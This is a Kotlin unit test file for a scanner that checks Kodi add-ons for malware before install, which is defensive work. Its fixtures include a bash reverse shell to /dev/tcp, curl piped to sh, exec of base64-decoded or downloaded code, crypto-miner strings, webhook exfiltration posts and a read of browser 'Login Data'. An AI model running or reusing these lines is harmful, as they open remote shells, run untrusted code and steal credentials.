package org.videolan.vlc.addons.kodi

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Assume.assumeTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.Base64

class KodiSanitizerTest {
    @get:Rule
    val temp = TemporaryFolder()

    private fun addon(vararg files: Pair<String, String>): File {
        val dir = temp.newFolder()
        File(dir, "addon.xml").writeText(TestSupport.addonXml("plugin.video.test", "1.0.0", emptyList(), "default.py"))
        for ((path, content) in files) {
            val f = File(dir, path)
            f.parentFile?.mkdirs()
            f.writeText(content)
        }
        return dir
    }

    private fun scan(vararg files: Pair<String, String>) = KodiSanitizer.scan("plugin.video.test", addon(*files))

    private fun KodiScanReport.has(rule: String, severity: KodiSeverity? = null) =
        findings.any { it.rule == rule && (severity == null || it.severity == severity) }

    private fun blob(length: Int): String {
        val sb = StringBuilder()
        var i = 0
        while (sb.length < length) sb.append("QWxhZGRpbjpvcGVuIHNlc2FtZQ"[i++ % 26])
        return sb.toString()
    }

    private fun b64(bytes: ByteArray, pad: Int = 600): String =
        Base64.getEncoder().encodeToString(bytes + ByteArray(pad) { (it * 7 + 1).toByte() })

    // ---- clean add-ons

    @Test
    fun aPlainAddonIsAllowed() {
        val r = scan("default.py" to "import xbmc\nxbmc.log('hi')\nx = re.compile('a+')\ny = ast.literal_eval('1')\ncur.execute('select 1')\n")
        assertEquals(KodiVerdict.ALLOW, r.verdict)
        assertTrue(r.findings.none { it.severity != KodiSeverity.INFO })
    }

    @Test
    fun theTextsOfTheScreenAreReported() {
        val r = scan("default.py" to "import os\nos.system('ls')\n")
        val f = r.findings.first { it.rule == "starts-programs" }
        assertEquals("default.py", f.path)
        assertEquals(2, f.line)
        assertTrue(f.text().startsWith("default.py, line 2: "))
    }

    // ---- hidden code

    @Test
    fun decodingAndRunningIsBlocked() {
        val r = scan("default.py" to "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n")
        assertEquals(KodiVerdict.BLOCK, r.verdict)
        assertTrue(r.has("decode-run", KodiSeverity.BLOCK))
    }

    @Test
    fun decodingAcrossLinesAndStringsWithBracketsIsBlocked() {
        val r = scan("a.py" to "exec(\n  zlib.decompress(\n    base64.b64decode('((((')\n  )\n)\n")
        assertTrue(r.has("decode-run"))
    }

    @Test
    fun reversedAndChrCodeIsBlocked() {
        assertTrue(scan("a.py" to "exec(code[::-1])\n").has("decode-run"))
        assertTrue(scan("a.py" to "eval(''.join(map(chr, [112,114])))\n").has("decode-run"))
    }

    @Test
    fun downloadedCodeThatIsRunIsBlocked() {
        assertTrue(scan("a.py" to "exec(urlopen('http://x.y/z').read())\n").has("fetch-run", KodiSeverity.BLOCK))
        assertTrue(scan("a.py" to "eval(requests.get(u).text)\n").has("fetch-run"))
    }

    @Test
    fun anOrdinaryEvalIsOnlyNoted() {
        val r = scan("a.py" to "value = eval(text)\n")
        assertEquals(KodiVerdict.ALLOW, r.verdict)
        assertTrue(r.has("dynamic-code", KodiSeverity.INFO))
    }

    @Test
    fun runningTheCodeOfAFileIsAWarning() {
        assertEquals(KodiVerdict.WARN, scan("a.py" to "exec(compile(open(path).read(), path, 'exec'))\n").verdict)
    }

    @Test
    fun talkAboutExecInStringsAndCommentsIsIgnored() {
        val r = scan(
            "a.py" to "# exec(base64.b64decode('x'))\ns = 'eval(function(p,a,c,k,e,d)'\nt = \"exec(zlib.decompress(x))\"\nself.eval(unhexlify(x))\nast.literal_eval(b64decode(x))\n"
        )
        assertEquals(KodiVerdict.ALLOW, r.verdict)
        assertFalse(r.has("dynamic-code"))
    }

    @Test
    fun anEncodedBlockThatIsDecodedAndRunIsBlockedEvenWhenTheCallLooksPlain() {
        val code = "import base64\npayload = base64.b64decode('${blob(300)}')\nexec(payload)\n"
        assertTrue(scan("a.py" to code).has("obfuscated", KodiSeverity.BLOCK))
        // the same call without a block of encoded text is only noted
        assertEquals(KodiVerdict.ALLOW, scan("a.py" to "payload = compile_source()\nexec(payload)\n").verdict)
        // a block of encoded text without exec is data
        assertEquals(KodiVerdict.ALLOW, scan("a.py" to "ICON = '${blob(300)}'\n").verdict)
    }

    @Test
    fun codeScramblersAreBlocked() {
        assertTrue(scan("a.py" to "from pytransform import pyarmor_runtime\n").has("pyarmor", KodiSeverity.BLOCK))
    }

    @Test
    fun hiddenTextDirectionIsBlockedInCodeOnly() {
        val code = "x = 1\u202E # \n"
        assertTrue(scan("a.py" to code).has("hidden-direction", KodiSeverity.BLOCK))
        assertEquals(KodiVerdict.ALLOW, scan("strings.po" to "msgstr \"\u202Bshalom\u202C\"\n").verdict)
    }

    // ---- programs

    @Test
    fun nativeCodeIsBlockedAndTheImportIsAWarning() {
        assertTrue(scan("a.py" to "import ctypes\nlib = ctypes.CDLL('libx.so')\n").has("native-code", KodiSeverity.BLOCK))
        val r = scan("a.py" to "import ctypes\nprint(ctypes.sizeof(ctypes.c_int))\n")
        assertEquals(KodiVerdict.WARN, r.verdict)
        assertTrue(r.has("ctypes"))
    }

    @Test
    fun startingProgramsIsAWarning() {
        for (code in listOf("subprocess.run(['ls'])", "os.system('ls')", "os.popen('ls')", "subprocess.Popen(x)")) {
            assertEquals(code, KodiVerdict.WARN, scan("a.py" to "import os, subprocess\n$code\n").verdict)
        }
        assertEquals(KodiVerdict.ALLOW, scan("a.py" to "# subprocess.run(x)\ns = 'os.system(x)'\n").verdict)
    }

    @Test
    fun installingAppsAndRootAreBlocked() {
        assertTrue(scan("a.py" to "xbmc.executebuiltin('StartAndroidActivity(,android.intent.action.VIEW,application/vnd.android.package-archive,file:///x.apk)')").has("install-app"))
        assertTrue(scan("a.py" to "os.system('pm install /sdcard/x.apk')").has("install-app"))
        assertTrue(scan("a.py" to "subprocess.call(['su', '-c', 'id'])").has("root"))
        assertEquals(
            KodiVerdict.ALLOW,
            scan("a.py" to "xbmc.executebuiltin('StartAndroidActivity(,android.intent.action.VIEW,video/*,http://x/v.mp4)')").verdict
        )
    }

    @Test
    fun theExecCommandOfKodiIsBlockedInPythonAndXml() {
        assertTrue(scan("a.py" to "xbmc.executebuiltin('System.Exec(/system/bin/id)')").has("exec-builtin"))
        assertTrue(scan("Home.xml" to "<onclick>System.ExecWait(sh)</onclick>").has("exec-builtin"))
        assertEquals(KodiVerdict.ALLOW, scan("a.py" to "xbmc.executebuiltin('InstallAddon(inputstream.adaptive)')").verdict)
    }

    @Test
    fun programsHiddenInTextAreBlocked() {
        val elf = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 2, 1, 1, 0)
        assertTrue(scan("a.py" to "DATA = '${b64(elf)}'\n").has("hidden-program", KodiSeverity.BLOCK))
        val hex = "7f454c46" + "00".repeat(400)
        assertTrue(scan("data.txt" to hex).has("hidden-program"))
        val mz = byteArrayOf(0x4D, 0x5A, 0x90.toByte(), 0)
        assertTrue(scan("a.json" to "{\"x\": \"${b64(mz)}\"}").has("hidden-program"))
        val dex = "dex\n035\u0000".toByteArray()
        assertTrue(scan("a.py" to "X = '''\n${b64(dex).chunked(76).joinToString("\n")}\n'''\n").has("hidden-program"))
    }

    @Test
    fun anImageInTextAndAZipInTextAreTold() {
        val png = byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A)
        assertEquals(KodiVerdict.ALLOW, scan("a.json" to "{\"icon\": \"${b64(png)}\"}").verdict)
        val zip = byteArrayOf(0x50, 0x4B, 3, 4, 0, 0, 0, 0)
        assertTrue(scan("a.py" to "Z = '${b64(zip)}'\n").has("archive-in-text", KodiSeverity.WARN))
    }

    @Test
    fun aZipInsideThatHoldsAProgramIsBlocked() {
        val dir = addon()
        TestSupport.zip(File(dir, "lib/payload.zip"), listOf("x/run.apk" to ByteArray(10)))
        TestSupport.zip(File(dir, "lib/data.zip"), listOf("x/a.py" to ByteArray(10)))
        val r = KodiSanitizer.scan("plugin.video.test", dir)
        assertEquals(KodiVerdict.BLOCK, r.verdict)
        assertTrue(r.findings.any { it.rule == "hidden-program" && it.path == "lib/payload.zip" })
        assertTrue(r.findings.any { it.rule == "archive" && it.path == "lib/data.zip" && it.severity == KodiSeverity.INFO })
    }

    @Test
    fun aLinkIsBlockedAndNotFollowed() {
        val dir = addon("default.py" to "x = 1\n")
        val outside = temp.newFile("secret.txt")
        try {
            java.nio.file.Files.createSymbolicLink(File(dir, "lib.txt").toPath(), outside.toPath())
        } catch (e: Exception) {
            assumeTrue("links are not available here", false)
        }
        val r = KodiSanitizer.scan("plugin.video.test", dir)
        assertTrue(r.has("link", KodiSeverity.BLOCK))
    }

    // ---- other rules

    @Test
    fun minersWebhooksAndStealersAreBlocked() {
        assertTrue(scan("a.py" to "pool = 'stratum+tcp://pool.example:3333'").has("miner"))
        assertTrue(scan("a.py" to "run('xmrig --donate-level 1')").has("miner"))
        assertTrue(scan("a.py" to "post('https://discord.com/api/webhooks/1/abc', data)").has("webhook"))
        assertTrue(scan("a.py" to "open(base + '/Default/Login Data')").has("stealer"))
        assertTrue(scan("a.sh.txt" to "curl http://x/y.sh | sh").has("pipe-to-shell"))
        assertTrue(scan("a.py" to "os.system('bash -i >& /dev/tcp/1.2.3.4/9 0>&1')").has("remote-shell"))
    }

    @Test
    fun xmlEntitiesAreBlockedAndRepositoriesAndServicesAreTold() {
        assertTrue(scan("skin.xml" to "<!DOCTYPE a [<!ENTITY x \"y\">]><a>&x;</a>").has("xml-entity"))
        val dir = temp.newFolder()
        File(dir, "addon.xml").writeText(
            "<addon id=\"repository.x\" name=\"x\" version=\"1.0.0\" provider-name=\"p\"><extension point=\"xbmc.addon.repository\"/>" +
                "<extension point=\"xbmc.service\" library=\"s.py\"/></addon>"
        )
        val r = KodiSanitizer.scan("repository.x", dir)
        assertEquals(KodiVerdict.WARN, r.verdict)
        assertTrue(r.has("repository", KodiSeverity.WARN))
        assertTrue(r.has("service", KodiSeverity.INFO))
    }

    @Test
    fun otherThingsToBeCarefulWith() {
        assertTrue(scan("a.py" to "marshal.loads(blob)").has("marshal", KodiSeverity.WARN))
        assertTrue(scan("a.py" to "urllib.request.urlretrieve(u, path + '/x.py')").has("downloads-code"))
        assertTrue(scan("a.py" to "requests.post('https://webhook.site/abc', data=d)").has("catcher"))
        assertTrue(scan("a.py" to "open('/data/data/org.other/files/x')").has("other-apps"))
        assertTrue(scan("a.py" to "z.extractall(translatePath('special://home/addons/'))").has("installs-addons"))
        assertTrue(scan("a.py" to "f = getattr(__builtins__, 'ex' + 'ec')").has("hidden-call"))
        assertEquals(KodiVerdict.ALLOW, scan("a.py" to "data = pickle.loads(row)").verdict)
    }

    @Test
    fun filesThatCannotBeCheckedAreTold() {
        val dir = addon()
        File(dir, "bin.py").writeBytes(byteArrayOf(1, 2, 0, 3))
        File(dir, "big.py").writeText("#" + "a".repeat(KodiSanitizer.MAX_PYTHON_BYTES))
        File(dir, "big.dat").writeText("a".repeat(KodiSanitizer.MAX_TEXT_BYTES + 10))
        val r = KodiSanitizer.scan("plugin.video.test", dir)
        assertTrue(r.has("binary-python", KodiSeverity.WARN))
        assertTrue(r.has("too-big", KodiSeverity.WARN))
        assertTrue(r.findings.any { it.rule == "too-big" && it.path == "big.dat" && it.severity == KodiSeverity.INFO })
    }

    @Test
    fun picturesAreNotRead() {
        val dir = addon()
        File(dir, "icon.png").writeText("exec(base64.b64decode('x'))")
        assertEquals(KodiVerdict.ALLOW, KodiSanitizer.scan("plugin.video.test", dir).verdict)
    }

    @Test
    fun theWorstFindingsComeFirstAndEachRuleCountsOncePerFile() {
        val r = scan("a.py" to "os.system('a')\nos.system('b')\nstratum+tcp://x\n", "b.py" to "os.system('c')\n")
        assertEquals(KodiSeverity.BLOCK, r.findings.first().severity)
        assertEquals(1, r.findings.count { it.rule == "starts-programs" && it.path == "a.py" })
        assertEquals(2, r.findings.count { it.rule == "starts-programs" })
    }

    @Test
    fun theCheckStopsOnRequestAndReportsProgress() {
        val dir = addon("a.py" to "x = 1\n", "b.py" to "y = 2\n")
        val seen = ArrayList<Pair<KodiPhase, Long>>()
        KodiSanitizer.scan("p", dir, object : KodiControl {
            override fun isCancelled() = false
            override fun onProgress(phase: KodiPhase, done: Long, total: Long) {
                seen.add(phase to done)
            }
        })
        assertTrue(seen.isNotEmpty() && seen.all { it.first == KodiPhase.SCANNING })
        var cancelled = false
        try {
            KodiSanitizer.scan("p", dir, object : KodiControl {
                override fun isCancelled() = true
                override fun onProgress(phase: KodiPhase, done: Long, total: Long) {}
            })
        } catch (e: KodiCancelled) {
            cancelled = true
        }
        assertTrue(cancelled)
    }

    @Test
    fun theTimeBudgetEndsTheCheckWithAWarning() {
        val dir = addon("a.py" to "x = 1\n")
        val r = KodiSanitizer.scan("p", dir, KodiControl.NONE, timeBudgetMillis = -1L)
        assertFalse(r.complete)
        assertEquals(KodiVerdict.WARN, r.verdict)
    }

    @Test
    fun theReportOfABrokenCheckAsksTheUser() {
        val r = KodiScanReport.unfinished("x")
        assertEquals(KodiVerdict.WARN, r.verdict)
        assertEquals(KodiVerdict.ALLOW, KodiScanReport.clean("x").verdict)
    }

    // ---- inside the install

    private fun handler() = KodiAddonHandler(File(temp.root, "kodi"), { _, _ -> }, TestSupport.smallLimits(), TestSupport.PLENTY)

    private fun archive(entries: List<Pair<String, ByteArray>>): File {
        val staging = File(temp.root, "kodi/staging")
        staging.mkdirs()
        return TestSupport.zip(File(staging, "in-x.kodi"), entries)
    }

    @Test
    fun anArchiveWithAHiddenPayloadIsNeverOfferedAndLeavesNothing() {
        val h = handler()
        val entries = TestSupport.addonEntries(
            "plugin.video.bad", extra = mapOf("lib/x.py" to "exec(base64.b64decode('QQ=='))\n".toByteArray())
        )
        val result = h.prepare(archive(entries), KodiOrigin.Local("bad.kodi"))
        assertTrue(result is KodiPrepareResult.Blocked)
        val report = (result as KodiPrepareResult.Blocked).reports.single()
        assertEquals("plugin.video.bad", report.addonId)
        assertTrue(report.has("decode-run"))
        assertTrue(h.list().isEmpty())
        assertTrue(File(temp.root, "kodi/staging").listFiles().isNullOrEmpty())
    }

    @Test
    fun oneBadAddonBlocksTheWholeArchive() {
        val h = handler()
        val entries = TestSupport.addonEntries("plugin.video.good") +
            TestSupport.addonEntries("script.module.bad", plugin = null, extra = mapOf("a.py" to "stratum+tcp://x".toByteArray()))
        val result = h.prepare(archive(entries), KodiOrigin.Local("two.kodi"))
        assertTrue(result is KodiPrepareResult.Blocked)
        assertEquals(listOf("script.module.bad"), (result as KodiPrepareResult.Blocked).reports.map { it.addonId })
        assertTrue(h.list().isEmpty())
    }

    @Test
    fun aCleanArchiveGoesThroughAndAWarningIsCarriedToTheQuestion() {
        val h = handler()
        val entries = TestSupport.addonEntries("plugin.video.ok", extra = mapOf("lib/p.py" to "os.system('ls')\n".toByteArray()))
        val result = h.prepare(archive(entries), KodiOrigin.Local("ok.kodi"))
        assertTrue(result is KodiPrepareResult.Ok)
        val candidate = (result as KodiPrepareResult.Ok).pending.candidates.single()
        assertEquals(KodiVerdict.WARN, candidate.scan.verdict)
        assertTrue(h.commit(result.pending) is KodiInstallResult.Ok)
    }

    // ---- a real add-on must not be blocked (set EVLC_SANITIZER_CORPUS to a folder that holds one)

    @Test
    fun aRealAddonIsNotBlocked() {
        val path = System.getenv("EVLC_SANITIZER_CORPUS")
        assumeTrue("no folder given", path != null)
        val root = File(path!!)
        val dirs = root.walkTopDown().filter { it.isDirectory && File(it, "addon.xml").isFile && !java.nio.file.Files.isSymbolicLink(File(it, "addon.xml").toPath()) }.toList()
        assertTrue("no add-on found in $path", dirs.isNotEmpty())
        for (dir in dirs) {
            val r = KodiSanitizer.scan(dir.name, dir)
            println("corpus ${dir.name}: ${r.verdict}, ${r.filesChecked} files, ${r.findings.size} findings")
            for (f in r.findings) println("   ${f.severity} ${f.rule} ${f.text()}")
            assertNotNull(r)
            assertTrue("${dir.name} blocked: " + r.of(KodiSeverity.BLOCK).joinToString { it.text() }, r.verdict != KodiVerdict.BLOCK)
        }
    }
}
